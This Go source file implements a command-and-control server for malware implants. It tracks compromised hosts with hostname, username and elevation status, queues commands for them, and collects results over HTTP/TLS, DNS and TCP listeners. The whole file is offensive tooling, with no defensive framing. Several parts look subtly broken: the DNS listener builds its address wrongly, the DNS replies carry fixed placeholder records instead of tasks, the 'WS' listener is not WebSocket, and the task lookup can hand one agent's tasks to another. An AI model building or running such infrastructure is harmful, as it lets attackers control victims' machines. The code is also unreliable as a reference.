package c2

import (
	"crypto/tls"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"sync"
	"time"

	"alfannan/core"
)

type C2Server struct {
	Config      core.C2Config
	Listeners   []net.Listener
	Agents      map[string]*Agent
	mu          sync.RWMutex
	StartedAt   time.Time
	TaskQueue   chan Task
	Results     chan Result
	stopCh      chan struct{}
	httpServer  *http.Server
	TaskResults map[string][]Result
	PendingTasks map[string][]Task
}

type Agent struct {
	ID        string    `json:"id"`
	Hostname  string    `json:"hostname"`
	Username  string    `json:"username"`
	OS        string    `json:"os"`
	Arch      string    `json:"arch"`
	IP        string    `json:"ip"`
	PID       int       `json:"pid"`
	Elevated  bool      `json:"elevated"`
	FirstSeen time.Time `json:"first_seen"`
	LastSeen  time.Time `json:"last_seen"`
	Sleep     int       `json:"sleep"`
	Jitter    int       `json:"jitter"`
	Protocol  string    `json:"protocol"`
}

type Task struct {
	ID        string          `json:"id"`
	AgentID   string          `json:"agent_id"`
	Command   string          `json:"command"`
	Args      json.RawMessage `json:"args"`
	CreatedAt time.Time       `json:"created_at"`
	Timeout   int             `json:"timeout"`
}

type Result struct {
	TaskID   string          `json:"task_id"`
	AgentID  string          `json:"agent_id"`
	Success  bool            `json:"success"`
	Output   json.RawMessage `json:"output"`
	Error    string          `json:"error,omitempty"`
	Duration time.Duration   `json:"duration"`
}

func NewC2Server(cfg core.C2Config) *C2Server {
	return &C2Server{
		Config:      cfg,
		Agents:      make(map[string]*Agent),
		TaskQueue:   make(chan Task, 1000),
		Results:     make(chan Result, 1000),
		stopCh:      make(chan struct{}),
		StartedAt:   time.Now(),
		TaskResults: make(map[string][]Result),
		PendingTasks: make(map[string][]Task),
	}
}

func (s *C2Server) Start() error {
	if s.Config.EnableHTTP {
		go s.startHTTPListener()
	}

	if s.Config.EnableDNS {
		go s.startDNSListener()
	}

	if s.Config.EnableWS {
		go s.startWSListener()
	}

	go s.taskProcessor()

	return nil
}

func (s *C2Server) Stop() {
	close(s.stopCh)
	if s.httpServer != nil {
		s.httpServer.Close()
	}
}

func (s *C2Server) startHTTPListener() {
	addr := fmt.Sprintf("%s:%d", s.Config.ListenAddr, s.Config.ListenPort)

	mux := http.NewServeMux()
	mux.HandleFunc("/", s.handleHTTPRequest)

	tlsConfig := &tls.Config{
		MinVersion: tls.VersionTLS12,
	}

	if s.Config.CertFile != "" && s.Config.KeyFile != "" {
		cert, err := tls.LoadX509KeyPair(s.Config.CertFile, s.Config.KeyFile)
		if err == nil {
			tlsConfig.Certificates = []tls.Certificate{cert}
		}
	}

	s.httpServer = &http.Server{
		Addr:      addr,
		Handler:   mux,
		TLSConfig: tlsConfig,
	}

	if tlsConfig.Certificates != nil {
		s.httpServer.ListenAndServeTLS("", "")
	} else {
		s.httpServer.ListenAndServe()
	}
}

func (s *C2Server) startDNSListener() {
	addr := fmt.Sprintf("%s:%d", s.Config.ListenAddr, s.Config.DNSDelay)
	if s.Config.DNSResolver != "" {
		addr = s.Config.DNSResolver
	}

	conn, err := net.ListenPacket("udp", addr+":53")
	if err != nil {
		return
	}
	defer conn.Close()

	buf := make([]byte, 4096)
	for {
		select {
		case <-s.stopCh:
			return
		default:
			n, addr, err := conn.ReadFrom(buf)
			if err != nil {
				continue
			}
			go s.handleDNSQuery(conn, addr, buf[:n])
		}
	}
}

func (s *C2Server) startWSListener() {
	addr := fmt.Sprintf("%s:%d", s.Config.ListenAddr, s.Config.ListenPort+1)
	listener, err := net.Listen("tcp", addr)
	if err != nil {
		return
	}
	defer listener.Close()

	for {
		select {
		case <-s.stopCh:
			return
		default:
			conn, err := listener.Accept()
			if err != nil {
				continue
			}
			go s.handleWSConnection(conn)
		}
	}
}

func (s *C2Server) taskProcessor() {
	for {
		select {
		case <-s.stopCh:
			return
		case task := <-s.TaskQueue:
			go s.processTask(task)
		case result := <-s.Results:
			s.handleResult(result)
		}
	}
}

func (s *C2Server) processTask(task Task) {
	s.mu.Lock()
	defer s.mu.Unlock()

	agentTasks := s.PendingTasks[task.AgentID]
	agentTasks = append(agentTasks, task)
	s.PendingTasks[task.AgentID] = agentTasks
}

func (s *C2Server) handleResult(result Result) {
	s.mu.Lock()
	defer s.mu.Unlock()

	agentResults := s.TaskResults[result.AgentID]
	agentResults = append(agentResults, result)

	maxResults := 1000
	if len(agentResults) > maxResults {
		agentResults = agentResults[len(agentResults)-maxResults:]
	}
	s.TaskResults[result.AgentID] = agentResults
}

func (s *C2Server) RegisterAgent(agent *Agent) {
	s.mu.Lock()
	defer s.mu.Unlock()
	agent.LastSeen = time.Now()
	if existing, ok := s.Agents[agent.ID]; ok {
		existing.LastSeen = time.Now()
		existing.IP = agent.IP
		return
	}
	agent.FirstSeen = time.Now()
	s.Agents[agent.ID] = agent
}

func (s *C2Server) GetAgent(id string) *Agent {
	s.mu.RLock()
	defer s.mu.RUnlock()
	return s.Agents[id]
}

func (s *C2Server) ListAgents() []*Agent {
	s.mu.RLock()
	defer s.mu.RUnlock()
	agents := make([]*Agent, 0, len(s.Agents))
	for _, a := range s.Agents {
		agents = append(agents, a)
	}
	return agents
}

func (s *C2Server) SendTask(agentID string, command string, args interface{}) (string, error) {
	argsData, err := json.Marshal(args)
	if err != nil {
		return "", err
	}

	task := Task{
		ID:        fmt.Sprintf("task-%d", time.Now().UnixNano()),
		AgentID:   agentID,
		Command:   command,
		Args:      argsData,
		CreatedAt: time.Now(),
	}

	select {
	case s.TaskQueue <- task:
		return task.ID, nil
	default:
		return "", fmt.Errorf("task queue full")
	}
}

func (s *C2Server) handleHTTPRequest(w http.ResponseWriter, r *http.Request) {
	body, err := io.ReadAll(r.Body)
	if err != nil {
		http.Error(w, "bad request", 400)
		return
	}
	defer r.Body.Close()

	var agent Agent
	if err := json.Unmarshal(body, &agent); err == nil && agent.ID != "" {
		s.RegisterAgent(&agent)
	}

	tasks := s.getTasksForAgent(r.RemoteAddr)
	json.NewEncoder(w).Encode(tasks)
}

func (s *C2Server) getTasksForAgent(addr string) []Task {
	s.mu.Lock()
	defer s.mu.Unlock()

	var agentID string
	for id, agent := range s.Agents {
		if agent.IP == addr || agent.ID == addr {
			agentID = id
			break
		}
	}
	if agentID == "" {
		for id := range s.Agents {
			agentID = id
			break
		}
	}

	pending := s.PendingTasks[agentID]
	delete(s.PendingTasks, agentID)
	if pending == nil {
		return []Task{}
	}
	return pending
}

func (s *C2Server) handleDNSQuery(conn net.PacketConn, addr net.Addr, data []byte) {
	if len(data) < 12 {
		return
	}

	_ = binary.BigEndian.Uint16(data[:2])
	queryStart := 12
	for queryStart < len(data) && data[queryStart] != 0 {
		labelLen := int(data[queryStart])
		if labelLen == 0 || queryStart+labelLen+1 > len(data) {
			return
		}
		queryStart += labelLen + 1
	}
	if queryStart+4 >= len(data) {
		return
	}
	queryStart++

	domainLabels := []string{}
	pos := 12
	for pos < len(data) && data[pos] != 0 {
		labelLen := int(data[pos])
		if labelLen == 0 || pos+labelLen+1 > len(data) {
			break
		}
		domainLabels = append(domainLabels, string(data[pos+1:pos+1+labelLen]))
		pos += labelLen + 1
	}

	if len(domainLabels) < 2 {
		return
	}

	agentID := ""
	if len(domainLabels) > 2 {
		_ = domainLabels[len(domainLabels)-2] + "." + domainLabels[len(domainLabels)-1] // domain
		agentID = domainLabels[0]
	}

	tasks := s.getTasksForAgent(agentID)

	response := make([]byte, len(data)+len(tasks)*16+16)
	copy(response, data[:2])
	binary.BigEndian.PutUint16(response[2:4], 0x8180)
	binary.BigEndian.PutUint16(response[4:6], 1)
	binary.BigEndian.PutUint16(response[6:8], uint16(len(tasks)+1))
	binary.BigEndian.PutUint16(response[8:10], 0)
	binary.BigEndian.PutUint16(response[10:12], 0)
	copy(response[12:], data[12:queryStart])

	offset := queryStart
	response[offset] = 0xC0
	response[offset+1] = 0x0C
	offset += 2

	for i := 0; i <= len(tasks) && offset+16 < len(response); i++ {
		binary.BigEndian.PutUint16(response[offset:], 0x0001)
		binary.BigEndian.PutUint16(response[offset+2:], 0x0001)
		binary.BigEndian.PutUint32(response[offset+4:], 60)
		binary.BigEndian.PutUint16(response[offset+8:], 4)
		ip := 0x01010101
		binary.BigEndian.PutUint32(response[offset+10:], uint32(ip))
		offset += 14
	}

	conn.WriteTo(response[:offset], addr)
}

func (s *C2Server) handleWSConnection(conn net.Conn) {
	defer conn.Close()

	decoder := json.NewDecoder(conn)
	encoder := json.NewEncoder(conn)

	var agent Agent
	if err := decoder.Decode(&agent); err == nil {
		s.RegisterAgent(&agent)
	}

	for {
		var result Result
		if err := decoder.Decode(&result); err != nil {
			break
		}
		s.Results <- result

		tasks := s.getTasksForAgent(conn.RemoteAddr().String())
		if err := encoder.Encode(tasks); err != nil {
			break
		}
	}
}


